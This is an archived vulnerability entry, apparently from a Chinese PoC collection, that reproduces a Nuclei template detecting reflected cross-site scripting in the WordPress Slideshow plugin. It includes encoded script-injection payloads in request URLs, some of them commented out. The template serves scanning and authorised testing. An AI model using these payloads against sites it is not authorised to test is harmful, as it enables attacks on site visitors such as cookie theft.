---
title: 'wp-slideshow-xss: WordPress Slideshow - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Slideshow
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-slideshow-xss.yaml
biupoc_url: https://poc.biu.life/ti/CO1J1YOBvfFsnmiO-QZB2uzJp8xu18G_jg8gLO9ZqtPnjoOWjazvf9oHMDTrfQE7XWMGMd-6X1h-rWNoVWRJltZjhLMGy6Thrg3_TYQ3
references:
- https://github.com/daffainfo/my-nuclei-templates/blob/main/wp-slideshow-xss.yaml
- https://www.sentinelone.com/vulnerability-database/cve-2026-5767/
- https://www.sentinelone.com/vulnerability-database/cve-2026-1885/
- https://patchstack.com/database/wordpress/plugin/wp-simple-slideshow/vulnerability/wordpress-wp-simple-slideshow-plugin-1-0-reflected-cross-site-scripting-xss-vulnerability
- https://wpscan.com/vulnerability/035fe129-2411-451c-b544-0e3621e57b81/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-slideshow-multiple-cross-site-scripting-and-information-disclosure-vulnerabilities-2-1-12/
- https://freshysites.com/security-bulletins/wordpress-security-bulletin-slideshow-wp-plugin-for-wordpress-cve-2026-1885/
---

# wp-slideshow-xss: WordPress Slideshow - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/CO1J1YOBvfFsnmiO-QZB2uzJp8xu18G_jg8gLO9ZqtPnjoOWjazvf9oHMDTrfQE7XWMGMd-6X1h-rWNoVWRJltZjhLMGy6Thrg3_TYQ3) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Slideshow
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Slideshow plugin contains multiple cross-site scripting vulnerabilities. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: wp-slideshow-xss

info:
  name: WordPress Slideshow - Cross-Site Scripting
  author: daffainfo
  severity: high
  description: WordPress Slideshow plugin contains multiple cross-site scripting vulnerabilities. An attacker can execute arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://www.exploit-db.com/exploits/37948
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-79
  metadata:
    max-request: 2
  tags: wordpress,xss,wp-plugin,edb,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /wp-content/plugins/slideshow-jquery-image-gallery/readme.txt HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        internal: true
        words:
          - 'Slideshow'
          - 'Stable tag:'
        condition: and

  - method: GET
    path:
      - '{{BaseURL}}/wp-content/plugins/slideshow-jquery-image-gallery/views/SlideshowPlugin/slideshow.php?randomId=%3C%2Fscript%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E'
      #  - '{{BaseURL}}/wp-content/plugins/slideshow-jquery-image-gallery/views/SlideshowPlugin/slideshow.php?slides[0][type]=text&slides[0][title]=%3Cscript%3Ealert%28123%29%3B%3C%2Fscript%3E'
      #  - '{{BaseURL}}/wp-content/plugins/slideshow-jquery-image-gallery/views/SlideshowPluginPostType/settings.php?settings[][group]=%3Cscript%3Ealert%28123%29%3B%3C%2Fscript%3E'
      #  - '{{BaseURL}}/wp-content/plugins/slideshow-jquery-image-gallery/views/SlideshowPluginPostType/style-settings.php?settings[0]&inputFields[0]=%3Cscript%3Ealert%28123%29%3B%3C%2Fscript%3E'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "</script><script>alert(document.domain)</script>"
        part: body

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 4a0a00473045022030481f9adb449afd43b5d01d1977425fe993f12e8b8eef5f8d9217241e09aec202210089884c1912d6a47e8ada3be4dd8bba608a5413b69a854212e150568bc7150f2b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-slideshow-xss-wordpress-slideshow-cross-site-scripting.yaml`](../../pocs/2025/2025_wp-slideshow-xss-wordpress-slideshow-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-slideshow-xss.yaml
- https://github.com/daffainfo/my-nuclei-templates/blob/main/wp-slideshow-xss.yaml
- https://www.sentinelone.com/vulnerability-database/cve-2026-5767/
- https://www.sentinelone.com/vulnerability-database/cve-2026-1885/
- https://patchstack.com/database/wordpress/plugin/wp-simple-slideshow/vulnerability/wordpress-wp-simple-slideshow-plugin-1-0-reflected-cross-site-scripting-xss-vulnerability
- https://wpscan.com/vulnerability/035fe129-2411-451c-b544-0e3621e57b81/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-slideshow-multiple-cross-site-scripting-and-information-disclosure-vulnerabilities-2-1-12/
- https://freshysites.com/security-bulletins/wordpress-security-bulletin-slideshow-wp-plugin-for-wordpress-cve-2026-1885/
